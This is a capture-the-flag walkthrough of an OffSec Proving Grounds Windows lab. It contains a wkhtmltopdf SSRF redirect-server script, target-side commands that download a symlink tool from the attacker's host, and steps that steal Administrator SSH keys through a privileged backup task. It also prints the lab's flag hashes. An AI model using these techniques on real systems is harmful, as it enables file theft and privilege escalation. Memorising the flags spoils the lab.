---
layout: post
title: "Offsec Proving Grounds - Symbolic Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-11-29
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, windows, ssrf, lfi, symlink, ssh-key]
img: ":2026-11-29-symbolic/thumbnail.png"
image_viewer_on: false
image_lazy_loader_on: false
---

## Overview

**Symbolic** — Windows · Intermediate Difficulty

Attack surface: ssrf, lfi, symlink, ssh-key, pdf-converter.

**local.txt:** `fc7a00a2490cdba153d1427a42de72c9`
**proof.txt:** `afd04d1b442119b6f419a887fab0aabc`

IP: 192.168.116.177
Kali: 192.168.45.218
Description: Gobuster → /pdfs/ exposed p4yl0ad SSH key in pre-existing PDF → pdfplumber extract → SSH as p4yl0ad → backup.ps1 scheduled task + CreateSymlink (GPZ) symlink → Administrator SSH key dropped to readable backup dir → root

local.txt flag: fc7a00a2490cdba153d1427a42de72c9
proof.txt flag: afd04d1b442119b6f419a887fab0aabc

```powershell
hostname; whoami; Get-Content C:\Users\Administrator\Desktop\proof.txt; Get-FileHash C:\Users\Administrator\Desktop\proof.txt -Algorithm MD5; ipconfig
```

## Vulnerabilities

| Vulnerability | Service | Impact |
|---|---|---|
| Sensitive file exposed in /pdfs/ directory | Web app | p4yl0ad SSH key accessible unauthenticated |
| SSRF (wkhtmltopdf redirect bypass) | Web app | Read arbitrary files under web server context |
| Backup task + file symlink (CreateSymlink) | Scheduled task | Extract Administrator SSH key |

## Attack Chain

1. Rustscan → ports 22, 80
2. Gobuster → `/pdfs/` → PDF containing p4yl0ad's SSH private key
3. pdfplumber extract → `chmod 600` → `ssh-keygen -y` validate → SSH as p4yl0ad
4. Enumerate `C:\backup\` → find `backup.ps1` running every 60s, reads `request.log`, writes to readable `C:\backup\logs\`
5. `mklink` blocked (no SeCreateSymbolicLinkPrivilege) → CreateSymlink.exe (GPZ Object Manager bypass)
6. Symlink `C:\xampp\htdocs\logs\request.log` → `C:\Users\Administrator\.ssh\id_rsa`
7. Wait 70s → backup task copies Admin key to `C:\backup\logs\<timestamp>` → `type` → SSH as Administrator

# Recon

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

Open ports: 22 (SSH), 80 (HTTP — XAMPP/Apache)

## Enumeration

Navigating to `http://192.168.116.177/` revealed a page-to-PDF converter web application. The app accepted a URL input and submitted it to `Process.php` via POST, which invoked `wkhtmltopdf` server-side to render the page and return a PDF.

I ran feroxbuster/gobuster to enumerate directories:

```bash
feroxbuster -u http://192.168.116.177 -w /usr/share/wordlists/dirb/common.txt
# or
gobuster dir -u http://192.168.116.177 -w /usr/share/wordlists/dirb/common.txt
```

Found `/pdfs/` — browsing it revealed a PDF already present containing p4yl0ad's SSH private key. Downloaded and extracted the key (see below).

SSRF testing (for reference / lateral use):

- Direct `file://` URLs in the input were blocked/sanitised
- `<iframe src="file:///...">` was also blocked
- The converter follows HTTP 302 redirects — redirect bypass works for reading arbitrary files via SSRF (used later during privesc research)

## Users & Credentials

| User | Credential | Method |
|---|---|---|
| p4yl0ad | SSH private key | Gobuster → `/pdfs/` → pre-existing PDF containing key → pdfplumber extract |
| Administrator | SSH private key | Backup task + CreateSymlink symlink → `C:\backup\logs\<timestamp>` |

## Initial Foothold

### Gobuster → /pdfs/ → p4yl0ad SSH key

I ran directory enumeration and found `/pdfs/`. Browsing the directory revealed a PDF already present on the server. The PDF contained p4yl0ad's OpenSSH private key. I downloaded it and extracted the key using pdfplumber (see extraction section below).

```bash
# Download the PDF
curl -s "http://192.168.116.177/pdfs/<filename>.pdf" -o /tmp/result.pdf
```

### SSRF via wkhtmltopdf — redirect bypass (technique reference)

The PDF converter at `/Process.php` has an SSRF vulnerability. Direct `file://` and iframe are blocked, but wkhtmltopdf follows HTTP 302 redirects. Use a Python redirect server to read arbitrary files from the target system under the web server's security context:

```python
# /tmp/redirect.py
from http.server import HTTPServer, BaseHTTPRequestHandler

class R(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(302)
        self.send_header('Location', 'file:///C:/Windows/win.ini')  # PoC — change target as needed
        self.end_headers()

    def log_message(self, *a):
        pass

HTTPServer(('0.0.0.0', 8000), R).serve_forever()
```

```bash
python3 /tmp/redirect.py

# submit Kali URL — wkhtmltopdf follows redirect to file://
curl -s -X POST "http://$ip/Process.php" \
  --data-urlencode "url=http://192.168.45.218:8000/" -L -o /tmp/result.pdf
```

Confirmed SSRF working — `win.ini` contents appeared in the returned PDF.

I then changed the redirect target to p4yl0ad's SSH private key (default Windows OpenSSH path):

```python
self.send_header('Location', 'file:///C:/Users/p4yl0ad/.ssh/id_rsa')
```

Re-ran the curl and extracted the key from the PDF (see extraction section below).

### SSH as p4yl0ad

```bash
chmod 600 id_rsa
ssh-keygen -y -f id_rsa   # validated clean
ssh -i id_rsa p4yl0ad@192.168.116.177
```

Retrieved `local.txt`: `fc7a00a2490cdba153d1427a42de72c9`

### Extracting SSH key from the PDF — do NOT use pdftotext

`pdftotext` mangles OpenSSH private keys: merges the BEGIN header with the first base64 line, drops a hyphen from the markers, adds blank lines. The key will show `invalid format`.

**Method 1 — pdfplumber (most reliable):**

```bash
python3 -c "
import pdfplumber
with pdfplumber.open('/tmp/result.pdf') as pdf:
    for page in pdf.pages:
        print(page.extract_text())
" | grep -A100 'BEGIN OPENSSH' | grep -B1 -A100 'END OPENSSH'
```

Pipe the output directly into the key file:

```bash
python3 -c "
import pdfplumber
with pdfplumber.open('/tmp/result.pdf') as pdf:
    for page in pdf.pages:
        print(page.extract_text())
" | sed -n '/BEGIN OPENSSH/,/END OPENSSH/p' > id_rsa

chmod 600 id_rsa
ssh-keygen -y -f id_rsa   # validate — should print the public key
```

**Method 2 — Burp PDF viewer (manual fallback):**

1. Send request to Repeater
2. Right-click response → "Show response in browser"
3. Browser renders the PDF — text is selectable and copy-pasteable without encoding issues
4. Copy key → paste into file → `chmod 600`

**Key signs of a mangled key:**

- `Load key: invalid format` from ssh
- `ssh-keygen -y -f id_rsa` also fails
- Key file has blank line after `-----BEGIN` or only 4 hyphens at END marker

## Privesc

### Enumeration

I ran `whoami /all` and found:

- High Mandatory Level
- SeTcbPrivilege (enabled) — but NOT SeCreateSymbolicLinkPrivilege
- p4yl0ad is a standard user

```
C:\Users\p4yl0ad> whoami /all
...
Privilege Name                            State
SeTcbPrivilege                            Enabled
...
Mandatory Label\High Mandatory Level
```

I manually enumerated writable directories and found `C:\backup\`:

```cmd
dir C:\backup\
dir C:\backup\backup.ps1
type C:\backup\backup.ps1
```

I found a running backup script at `C:\backup\backup.ps1`:

```powershell
$log = "C:\xampp\htdocs\logs\request.log"
$backup = "C:\backup\logs"
while($true) {
    copy $log $backup\$(get-date -f MM-dd-yyyy_HH_mm_s)
    Start-Sleep -s 60
}
```

The script copies `request.log` to a timestamped file in `C:\backup\logs\` every 60 seconds. The backup task runs as a privileged account (can read Administrator's files).

Key permissions checked with `icacls`:

```
C:\xampp\htdocs\logs\  → SYMBOLIC\p4yl0ad:(OI)(CI)(F)   ← full control
C:\backup\logs\        → BUILTIN\Users:(I)(OI)(CI)(RX)   ← readable by p4yl0ad
                         BUILTIN\Users:(I)(CI)(AD)        ← can create files
                         BUILTIN\Users:(I)(CI)(WD)
C:\backup\backup.ps1   → BUILTIN\Users:(I)(RX)           ← read/execute only
```

### Dead ends

- `mklink C:\xampp\htdocs\logs\request.log C:\Users\Administrator\.ssh\id_rsa` → "You do not have sufficient privilege" — file symlinks require SeCreateSymbolicLinkPrivilege
- `type C:\Users\Administrator\.ssh\id_rsa` → "Access is denied" — standard DACL blocking p4yl0ad
- `icacls C:\backup\backup.ps1` → `BUILTIN\Users:(I)(RX)` — script is not writable, can't redirect source path
- `reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\AppModelUnlock` → no output — Developer Mode not enabled, so unprivileged `mklink` bypass unavailable
- Directory junction (`mklink /J`) approach blocked by filename mismatch — junction redirects the directory, but backup script looks for `request.log` which doesn't exist in `C:\Users\Administrator\.ssh\`

### File Symlink without SeCreateSymbolicLinkPrivilege — CreateSymlink (GPZ)

Standard `mklink` for file symlinks requires SeCreateSymbolicLinkPrivilege, which p4yl0ad lacks. Used Google Project Zero's CreateSymlink tool, which bypasses this using the Windows Object Manager junction + DosDevice namespace technique.

**On Kali:**

```bash
wget https://github.com/googleprojectzero/symboliclink-testing-tools/releases/download/v1.0/Release.7z -O /tmp/Release.7z
cd /tmp && 7z x Release.7z
python3 -m http.server 8000 --directory /tmp/Release
```

**On target:**

```powershell
# Download CreateSymlink.exe
(New-Object System.Net.WebClient).DownloadFile('http://192.168.45.218:8000/CreateSymlink.exe', 'C:\xampp\htdocs\CreateSymlink.exe')

# Create symlink: request.log → Administrator's id_rsa
# Keep this session open — symlink is in-memory, disappears on exit
C:\xampp\htdocs\CreateSymlink.exe C:\xampp\htdocs\logs\request.log C:\Users\Administrator\.ssh\id_rsa
```

Waited ~70 seconds for the backup task to fire:

```powershell
Start-Sleep -s 70
dir C:\backup\logs\ | Sort-Object LastWriteTime -Descending | Select-Object -First 3
type C:\backup\logs\<timestamp_file>
```

The backup task followed the symlink and copied Administrator's `id_rsa` contents into `C:\backup\logs\`. Since p4yl0ad has read access there, I recovered the key directly via `type`.

### SSH as Administrator

```bash
chmod 600 /tmp/admin_id_rsa
ssh -i /tmp/admin_id_rsa Administrator@192.168.116.177
```

```cmd
hostname & whoami & type C:\Users\Administrator\Desktop\proof.txt & ipconfig
```

**proof.txt: afd04d1b442119b6f419a887fab0aabc**

## Lessons Learned

1. **wkhtmltopdf blocks `file://` directly but follows HTTP 302 redirects.** The bypass is a one-line Python redirect server — wkhtmltopdf fetches your URL, receives the redirect, and follows it to `file://` without the app's input filter running again.

2. **Don't use `pdftotext` on OpenSSH private keys.** It merges the `-----BEGIN` line with the first base64 chunk and corrupts the key. Use `pdfplumber` or Burp's "Show response in browser" to get clean selectable text.

3. **Validate every recovered key before SSHing.** `ssh-keygen -y -f id_rsa` prints the public key on success and fails fast on a corrupt key — catches mangling issues before you waste time debugging SSH errors.

4. **High IL + SeTcbPrivilege ≠ SeCreateSymbolicLinkPrivilege.** Don't assume elevated token = all privileges. Check `whoami /priv` and confirm the specific privilege is present. `mklink` for files specifically needs `SeCreateSymbolicLinkPrivilege`.

5. **CreateSymlink (GPZ) bypasses `SeCreateSymbolicLinkPrivilege`** using the Windows Object Manager junction + DosDevice namespace technique. Download precompiled from the v1.0 release. Syntax: `CreateSymlink.exe <link> <target>`. The symlink is in-memory — keep the terminal session open until the privileged process reads the file.

6. **When a privileged task reads from a user-writable path, check whether you can read its output destination.** Here: p4yl0ad owned the source directory (`logs\`), the privileged task wrote output to `C:\backup\logs\`, and Users had RX on that destination — the full read chain was available once the symlink redirected the source.

7. **Directory junctions (`mklink /J`) don't bypass the filename mismatch problem.** Junctions redirect directories, not files. If the privileged process looks for `request.log` and the target directory has `id_rsa`, the copy fails. File-level redirection needs a file symlink.
